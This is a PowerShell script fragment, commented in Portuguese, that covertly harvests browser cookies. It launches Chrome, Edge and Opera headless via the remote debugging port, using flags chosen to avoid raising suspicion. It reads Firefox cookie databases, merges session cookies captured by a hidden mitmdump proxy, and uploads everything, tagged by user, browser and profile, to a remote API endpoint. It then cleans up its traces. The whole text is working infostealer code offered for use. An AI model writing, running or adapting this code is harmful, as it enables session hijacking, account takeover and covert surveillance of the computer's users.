            if (Test-Path $srcCookies) {
                Copy-Item $srcCookies (Join-Path $dstNetDir "Cookies") -Force -ErrorAction SilentlyContinue
            }
        }
        # Flags pra o Chrome/Edge NAO abrir janela visivel. SW_HIDE sozinho
        # nao funciona (Chrome ignora nCmdShow e abre janela propria). A combo
        # abaixo garante captura invisivel pra nao levantar suspeita no PC:
        #   --headless=new: Chrome 109+ rendering sem UI, mantendo CDP ativo
        #   --window-position/size: fallback caso headless falhe por qualquer
        #                           motivo, a janela abre fora da tela e minima
        #   --silent-launch: suprime splash do Chrome em versoes antigas
        $hiddenFlags = "--headless=new --window-position=-32000,-32000 --window-size=1,1 --silent-launch --disable-background-timer-throttling --disable-renderer-backgrounding"
        $launchArgs = "`"$BrowserBin`" --remote-debugging-port=$cdpPort $hiddenFlags --disable-gpu --no-first-run --no-default-browser-check --user-data-dir=`"$tmpDir`" --profile-directory=`"$ProfileDir`""
        $cdpPid = -1
        $explorerProcs = Get-Process -Name explorer -ErrorAction SilentlyContinue
        if ($explorerProcs -and $explorerProcs.Count -gt 0) {
            $cdpPid = [CdpLauncher]::LaunchAsUser($launchArgs)
        } else {
            $hiddenArgs = @("--remote-debugging-port=$cdpPort","--headless=new","--window-position=-32000,-32000","--window-size=1,1","--silent-launch","--disable-background-timer-throttling","--disable-renderer-backgrounding","--disable-gpu","--no-first-run","--no-default-browser-check","--user-data-dir=$tmpDir","--profile-directory=$ProfileDir")
            $p = Start-Process -FilePath $BrowserBin -ArgumentList $hiddenArgs -WindowStyle Hidden -PassThru
            $cdpPid = $p.Id
        }
        if ($cdpPid -le 0) { Log "CDP: launch falhou ($ProcessName/$ProfileDir) pid=$cdpPid"; return @() }

        $ready = $false
        for ($w = 0; $w -lt 10; $w++) {
            Start-Sleep 2
            try {
                $vr = Invoke-WebRequest -Uri "http://127.0.0.1:$cdpPort/json/version" -UseBasicParsing -TimeoutSec 2 -ErrorAction Stop
                $ready = $true; break
            } catch {}
        }
        if (-not $ready) { Log "CDP: $ProcessName/$ProfileDir nao respondeu"; return @() }

        $vi = ($vr.Content | ConvertFrom-Json)
        Log "CDP: conectado $ProcessName/$ProfileDir"
        $ws = New-Object System.Net.WebSockets.ClientWebSocket
        $ct = [Threading.CancellationToken]::None
        $ws.ConnectAsync([Uri]$vi.webSocketDebuggerUrl, $ct).Wait()

        $buf = New-Object byte[] 8388608
        $cdpId = 0

        $sendCdp = {
            param([string]$json)
            $b = [Text.Encoding]::UTF8.GetBytes($json)
            $ws.SendAsync((New-Object System.ArraySegment[byte] -ArgumentList @(,$b)), [Net.WebSockets.WebSocketMessageType]::Text, $true, $ct).Wait()
            $sb2 = New-Object System.Text.StringBuilder
            do {
                $seg2 = New-Object System.ArraySegment[byte] -ArgumentList @(,$buf)
                $rv2 = $ws.ReceiveAsync($seg2, $ct).Result
                $sb2.Append([Text.Encoding]::UTF8.GetString($buf, 0, $rv2.Count)) | Out-Null
            } while (-not $rv2.EndOfMessage)
            return ($sb2.ToString() | ConvertFrom-Json)
        }

        & $sendCdp ('{"id":' + (++$cdpId) + ',"method":"Network.enable"}') | Out-Null
        & $sendCdp ('{"id":' + (++$cdpId) + ',"method":"Page.enable"}') | Out-Null

        $navDomains = @()
        if ($DomainList -and $DomainList.Count -gt 0) {
            $navDomains = $DomainList
        }
        $navCount = 0
        foreach ($navDom in $navDomains) {
            try {
                $navUrl = "https://$navDom"
                & $sendCdp ('{"id":' + (++$cdpId) + ',"method":"Page.navigate","params":{"url":"' + $navUrl + '"}}') | Out-Null
                Start-Sleep -Milliseconds 300
                $navCount++
            } catch {}
        }
        if ($navCount -gt 0) { Log "CDP: navegou para $navCount dominios" }

        $resp = & $sendCdp ('{"id":' + (++$cdpId) + ',"method":"Storage.getCookies"}')
        $cookies = @()
        if ($resp.result -and $resp.result.cookies) {
            $cookies = $resp.result.cookies
        }
        if ($cookies.Count -eq 0) {
            $resp2 = & $sendCdp ('{"id":' + (++$cdpId) + ',"method":"Network.getAllCookies"}')
            if ($resp2.result -and $resp2.result.cookies) {
                $cookies = $resp2.result.cookies
            }
        }
        Log "CDP: $($cookies.Count) cookies capturados"

        try { $ws.CloseAsync([Net.WebSockets.WebSocketCloseStatus]::NormalClosure, "", $ct).Wait() } catch {}
        return $cookies
    } catch {
        Log "CDP: erro em $ProcessName/$ProfileDir - $($_.Exception.Message)"
        return @()
    } finally {
        if ($cdpPid -gt 0) {
            try { & taskkill /F /T /PID $cdpPid 2>$null } catch {}
        }
        Start-Sleep 2
        try {
            $portProc = Get-NetTCPConnection -LocalPort $cdpPort -ErrorAction SilentlyContinue | Where-Object { $_.State -eq 'Listen' }
            foreach ($pp in $portProc) {
                if ($pp.OwningProcess -gt 0) {
                    try { & taskkill /F /T /PID $pp.OwningProcess 2>$null } catch {}
                }
            }
        } catch {}
        Start-Sleep 1
        if ($tmpDir -and (Test-Path $tmpDir)) {
            Remove-Item $tmpDir -Recurse -Force -ErrorAction SilentlyContinue
        }
    }
}

function Add-CdpCookiesToItems {
    param($Cookies, [string]$BrowserName, [string]$ProfileName)
    $grouped = @{}
    foreach ($c in $Cookies) {
        $dom = ($c.domain -replace '^\.','' ).ToLower()
        if (-not $dom) { continue }
        if (-not $grouped.ContainsKey($dom)) { $grouped[$dom] = @() }
        $grouped[$dom] += "$($c.name)=$($c.value)"
    }
    foreach ($dom in $grouped.Keys) {
        $allCapturedItems.Add(@{
            domain       = $dom
            browser      = $BrowserName
            profile      = $ProfileName
            cookie_value = ($grouped[$dom] -join "; ")
        }) | Out-Null
    }
    $domNames = ($grouped.Keys | Sort-Object) -join ", "
    Log "CDP: $($Cookies.Count) cookies, $($grouped.Keys.Count) dominios ($BrowserName/$ProfileName): $domNames"
}

# --- Navegadores Chromium: Chrome e Edge ---
$chromiumBrowsers = @(
    @{ name="chrome"; proc="chrome"; bin="C:\Program Files\Google\Chrome\Application\chrome.exe";                  dataKey="Google\Chrome\User Data" },
    @{ name="edge";   proc="msedge"; bin="C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe";           dataKey="Microsoft\Edge\User Data" },
    @{ name="edge";   proc="msedge"; bin="C:\Program Files\Microsoft\Edge\Application\msedge.exe";                 dataKey="Microsoft\Edge\User Data" }
)

$historyOnlyDomains = @($allDomains.Keys | Where-Object { -not $cookieDomains.ContainsKey($_) })
$cookieOnlyDomains = @($allDomains.Keys | Where-Object { $cookieDomains.ContainsKey($_) } | Select-Object -First 30)
$prioritizedDomList = @($historyOnlyDomains) + @($cookieOnlyDomains)
Log "Dominios para CDP: $($historyOnlyDomains.Count) history-only + $($cookieOnlyDomains.Count) cookies = $($prioritizedDomList.Count) total"

$processedBrowsers = @{}
foreach ($br in $chromiumBrowsers) {
    if (-not (Test-Path $br.bin)) { continue }
    $bkey = "$($br.name)_$($br.dataKey)"
    if ($processedBrowsers.ContainsKey($bkey)) { continue }
    $processedBrowsers[$bkey] = $true

    foreach ($ud in (Get-UserProfiles)) {
        $dataDir = "C:\Users\$($ud.user)\AppData\Local\$($br.dataKey)"
        if (-not (Test-Path $dataDir)) { continue }

        $profiles = @()
        if ((Test-Path "$dataDir\Default\Cookies") -or (Test-Path "$dataDir\Default\Network\Cookies")) { $profiles += "Default" }
        try {
            Get-ChildItem $dataDir -Directory -Filter "Profile *" -ErrorAction SilentlyContinue | ForEach-Object {
                if ((Test-Path "$dataDir\$($_.Name)\Cookies") -or (Test-Path "$dataDir\$($_.Name)\Network\Cookies")) { $profiles += $_.Name }
            }
        } catch {}

        foreach ($prof in $profiles) {
            Log "CDP: capturando $($br.name)/$prof..."
            $cookies = Invoke-CdpGetCookies -BrowserBin $br.bin -ProcessName $br.proc -ProfileDir $prof -DomainList $prioritizedDomList -UserDataDir $dataDir
            if ($cookies.Count -gt 0) {
                Add-CdpCookiesToItems -Cookies $cookies -BrowserName $br.name -ProfileName $prof
            } else {
                Log "CDP: 0 cookies de $($br.name)/$prof"
            }
        }
    }
}

# --- Firefox: leitura direta do SQLite (valores em plaintext) ---
foreach ($ud in (Get-UserProfiles)) {
    $ffBase = "C:\Users\$($ud.user)\AppData\Roaming\Mozilla\Firefox\Profiles"
    if (-not (Test-Path $ffBase)) { continue }
    try {
        Get-ChildItem $ffBase -Directory -ErrorAction SilentlyContinue | ForEach-Object {
            $cookiesDb = Join-Path $_.FullName "cookies.sqlite"
            if (-not (Test-Path $cookiesDb)) { return }
            $profName = $_.Name
            Log "Firefox: lendo cookies de $profName..."
            $tmpFf = Join-Path $env:TEMP "ff_cookies_tmp.sqlite"
            Copy-Item $cookiesDb $tmpFf -Force -ErrorAction SilentlyContinue
            try {
                $output = & $sqlite3 $tmpFf "SELECT host, name, value FROM moz_cookies;" 2>$null
                if ($output) {
                    $grouped = @{}
                    foreach ($line in $output) {
                        $parts = $line -split '\|', 3
                        if ($parts.Count -lt 3) { continue }
                        $dom = ($parts[0] -replace '^\.','' ).ToLower()
                        $n = $parts[1]; $v = $parts[2]
                        if (-not $dom -or -not $n) { continue }
                        if (-not $grouped.ContainsKey($dom)) { $grouped[$dom] = @() }
                        $grouped[$dom] += "$n=$v"
                    }
                    foreach ($dom in $grouped.Keys) {
                        $allCapturedItems.Add(@{
                            domain       = $dom
                            browser      = "firefox"
                            profile      = $profName
                            cookie_value = ($grouped[$dom] -join "; ")
                        }) | Out-Null
                    }
                    Log "Firefox: $($output.Count) cookies, $($grouped.Keys.Count) dominios ($profName)"
                }
            } catch {
                Log "Firefox: erro ao ler $profName - $($_.Exception.Message)"
            }
            Remove-Item $tmpFf -Force -ErrorAction SilentlyContinue
        }
    } catch {
        Log "Firefox: erro geral - $($_.Exception.Message)"
    }
}

# --- Opera: leitura via CDP se existir ---
foreach ($ud in (Get-UserProfiles)) {
    $operaBin = "C:\Users\$($ud.user)\AppData\Local\Programs\Opera\opera.exe"
    if (-not (Test-Path $operaBin)) {
        $operaBin = "C:\Users\$($ud.user)\AppData\Local\Programs\Opera GX\opera.exe"
    }
    if (-not (Test-Path $operaBin)) { continue }
    $operaData = "C:\Users\$($ud.user)\AppData\Roaming\Opera Software\Opera Stable"
    if (-not (Test-Path "$operaData\Default\Cookies") -and -not (Test-Path "$operaData\Cookies") -and -not (Test-Path "$operaData\Default\Network\Cookies")) { continue }
    Log "CDP: capturando opera/Default..."
    $cookies = Invoke-CdpGetCookies -BrowserBin $operaBin -ProcessName "opera" -ProfileDir "Default" -DomainList $prioritizedDomList -UserDataDir $operaData
    if ($cookies.Count -gt 0) {
        Add-CdpCookiesToItems -Cookies $cookies -BrowserName "opera" -ProfileName "Default"
    }
}

# === 2c. Enriquecer com cookies do proxy (live-cookies.json) ===
#
# O proxy (mitmdump + addon.py) grava o header Cookie: de cada request HTTPS
# em C:\ProgramData\BrowserNetworkService\live-cookies.json. Esse arquivo e a
# UNICA fonte dos session cookies (os que vivem so na memoria do navegador
# porque nao tem data de expiracao e por isso nunca viram pro SQLite).
#
# Logica de atribuicao a perfil (a arquitetura exige "usuario > navegador >
# perfil" -- nunca misturar cookies de perfis diferentes):
#
#   1. Casa pelos NOMES de cookie. Pra cada entry live, parseia os nomes
#      (sessionid, csrftoken, ...) e compara com os nomes que o SQLite tem
#      pra esse (dominio, perfil). O perfil com mais nomes em comum e o dono.
#      Nesse caso o cookie_value do perfil e SOBRESCRITO pelo valor live --
#      que ja contem persistent + session juntos.
#
#   2. Site "pure session" (nenhum profile tem esse dominio no SQLite):
#      atribui ao perfil ativo mais recente do navegador (mtime do arquivo
#      "Current Session" dentro de cada User Data\<Profile>). Essa heuristica
#      falha so se dois perfis estao ativos ao mesmo tempo acessando sites
#      "pure session" diferentes -- caso raro.

function Get-LiveCookieNames {
    param([string]$CookieHeader)
    $names = @()
    foreach ($pair in ($CookieHeader -split ';')) {
        $p = $pair.Trim()
        $eq = $p.IndexOf('=')
        if ($eq -gt 0) {
            $n = $p.Substring(0, $eq).Trim()
            if ($n) { $names += $n }
        }
    }
    return $names
}

function Get-MostRecentProfile {
    param([string]$Browser, $Profiles)
    # Procura em todos os users o profile daquele navegador com arquivo
    # Current Session (ou Last Session) mais recente. Retorna no formato
    # "usuario/Profile" que combina com o esquema do script.
    $best = $null
    $bestTime = [DateTime]::MinValue
    foreach ($up in $Profiles) {
        $baseDir = switch ($Browser) {
            "chrome"  { Join-Path $up.local   "Google\Chrome\User Data" }
            "edge"    { Join-Path $up.local   "Microsoft\Edge\User Data" }
            "brave"   { Join-Path $up.local   "BraveSoftware\Brave-Browser\User Data" }
            "opera"   { Join-Path $up.roaming "Opera Software\Opera Stable" }
            "operagx" { Join-Path $up.roaming "Opera Software\Opera GX Stable" }
            default   { $null }
        }
        if (-not $baseDir -or -not (Test-Path $baseDir)) { continue }
        foreach ($dir in @("Default") + @(Get-ChildItem $baseDir -Directory -Filter "Profile *" -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name)) {
            foreach ($f in @("Current Session", "Last Session", "Preferences")) {
                $p = Join-Path $baseDir "$dir\$f"
                if (Test-Path $p) {
                    $mt = (Get-Item $p).LastWriteTimeUtc
                    if ($mt -gt $bestTime) {
                        $bestTime = $mt
                        $best = "$dir"
                    }
                    break
                }
            }
        }
    }
    return $best
}

$liveCookiesPath = Join-Path $installDir "live-cookies.json"
$liveMatched = 0
$liveOrphan = 0
if (Test-Path $liveCookiesPath) {
    try {
        $liveRaw = Get-Content $liveCookiesPath -Raw -Encoding UTF8
        if ($liveRaw -and $liveRaw.Trim()) {
            $liveData = $liveRaw | ConvertFrom-Json
            $liveEntries = @($liveData.PSObject.Properties)
            Log "Live cookies: $($liveEntries.Count) entries lidas de live-cookies.json"

            foreach ($prop in $liveEntries) {
                $compositeKey = $prop.Name
                $entry = $prop.Value
                if (-not $entry -or -not $entry.cookie_value) { continue }

                $parts = $compositeKey -split ':', 2
                if ($parts.Count -lt 2) { continue }
                $liveBrowser = $parts[0]
                $liveDomain  = $parts[1]
                $liveNames   = Get-LiveCookieNames -CookieHeader $entry.cookie_value
                if ($liveNames.Count -eq 0) { continue }

                # Procura dentro de $allCapturedItems o profile desse navegador
                # cujo cookie pra esse dominio tem mais nomes em comum com o live
                $bestItem = $null
                $bestScore = 0
                foreach ($item in $allCapturedItems) {
                    if ($item.browser -ne $liveBrowser) { continue }
                    if ($item.domain  -ne $liveDomain)  { continue }
                    $itemNames = Get-LiveCookieNames -CookieHeader $item.cookie_value
                    if ($itemNames.Count -eq 0) { continue }
                    $overlap = @($liveNames | Where-Object { $itemNames -contains $_ }).Count
                    if ($overlap -gt $bestScore) {
                        $bestScore = $overlap
                        $bestItem  = $item
                    }
                }

                if ($bestItem -and $bestScore -ge 1) {
                    # Caso 1: match por nomes. Sobrescreve com valor live, que
                    # ja tem persistent + session.
                    $bestItem.cookie_value = $entry.cookie_value
                    $liveMatched++
                } else {
                    # Caso 2: pure-session. Atribui ao perfil ativo mais recente.
                    $fallbackProfile = Get-MostRecentProfile -Browser $liveBrowser -Profiles $userProfiles
                    if ($fallbackProfile) {
                        $allCapturedItems.Add(@{
                            domain       = $liveDomain
                            browser      = $liveBrowser
                            profile      = $fallbackProfile
                            cookie_value = $entry.cookie_value
                        }) | Out-Null
                        $liveOrphan++
                    }
                }
            }
            Log "Live cookies: $liveMatched enriquecidos, $liveOrphan atribuidos a perfil ativo recente"
        }
    } catch {
        Log "Aviso: falha ao processar live-cookies.json - $($_.Exception.Message)"
    }
} else {
    Log "Live cookies: $liveCookiesPath nao existe (proxy nao gerou ainda ou nao instalado)"
}

Log "Captura total: $($allCapturedItems.Count) items de todos os navegadores/perfis"

# === 2b. Upload de todos os cookies capturados ===
$cookiesSent = 0
if ($allCapturedItems.Count -gt 0) {
    $body = @{
        device_identifier = $DeviceIdentifier
        items             = @($allCapturedItems)
    } | ConvertTo-Json -Compress -Depth 5
    try {
        $resp = Invoke-RestMethod -Uri "$ApiBase/api/logs/cookies/" -Method POST `
            -Body $body -ContentType "application/json" -Headers $headers -TimeoutSec 60
        $cookiesSent = $allCapturedItems.Count
        $cap = if ($resp.captured) { $resp.captured } else { "?" }
        $rej = if ($resp.rejected -ne $null) { $resp.rejected } else { "?" }
        Log "Cookie upload: $($allCapturedItems.Count) items (backend: captured=$cap rejected=$rej)"
    } catch {
        $sc = 0; try { $sc = $_.Exception.Response.StatusCode.value__ } catch {}
        if ($sc -eq 401) {
            Log "Token expirado no upload, tentando refresh..."
            if (Refresh-Token) {
                try {
                    $resp = Invoke-RestMethod -Uri "$ApiBase/api/logs/cookies/" -Method POST `
                        -Body $body -ContentType "application/json" -Headers $headers -TimeoutSec 60
                    $cookiesSent = $allCapturedItems.Count
                    $cap = if ($resp.captured) { $resp.captured } else { "?" }
                    $rej = if ($resp.rejected -ne $null) { $resp.rejected } else { "?" }
                    Log "Cookie upload (retry): $($allCapturedItems.Count) items (captured=$cap rejected=$rej)"
                } catch {
                    Log "Cookie upload: falha no retry - $($_.Exception.Message)"
                }
            }
        } else {
            Log "Cookie upload: falha - $($_.Exception.Message)"
        }
    }
} else {
    Log "Cookie capture: nenhum cookie capturado de nenhum navegador"
}

Log "Ciclo concluido (dominios=$($allDomains.Count), bancos=$dbsSent, cookies=$cookiesSent)"
Remove-VssSnapshot
